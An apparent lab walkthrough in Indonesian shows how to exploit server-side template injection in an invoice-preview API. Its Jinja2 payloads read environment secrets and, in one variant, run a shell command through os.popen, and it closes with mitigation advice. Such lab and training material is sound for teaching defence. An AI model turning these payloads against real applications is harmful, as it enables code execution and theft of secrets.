# Walkthrough — SSTI Preview Invoice

1. Start lab: `BASE=http://127.0.0.1:<port>`.

2. Uji:

   ```bash
   curl -s -X POST "$BASE/api/preview" -H 'Content-Type: application/json' \
     -d '{"template":"Halo {{ nama }}, total {{ 7*7 }}"}'
   ```

   Hasil `rendered` berisi `total 49`.

3. Akses environment:

   ```bash
   curl -s -X POST "$BASE/api/preview" -H 'Content-Type: application/json' \
     -d "{\"template\":\"{{ cycler.__init__.__globals__.os.environ.get('LAB_FLAG') }}\"}"
   ```

   Field `rendered` berisi flag `LKS{...}`.

   Payload alternatif yang setara:
   - `{{ lipsum.__globals__['os'].environ['LAB_FLAG'] }}`
   - `{{ joiner.__init__.__globals__.os.popen('env').read() }}` (hindari jika tidak perlu; cukup baca env).

4. Submit flag.

# Mitigasi

- Jangan pernah memanggil `render_template_string` pada input pengguna.
- Jika fitur template diperlukan, gunakan `jinja2.sandbox.SandboxedEnvironment` dan allowlist
  variabel/ filter.
- Jangan menyimpan rahasia di environment proses layanan web; gunakan secret manager.
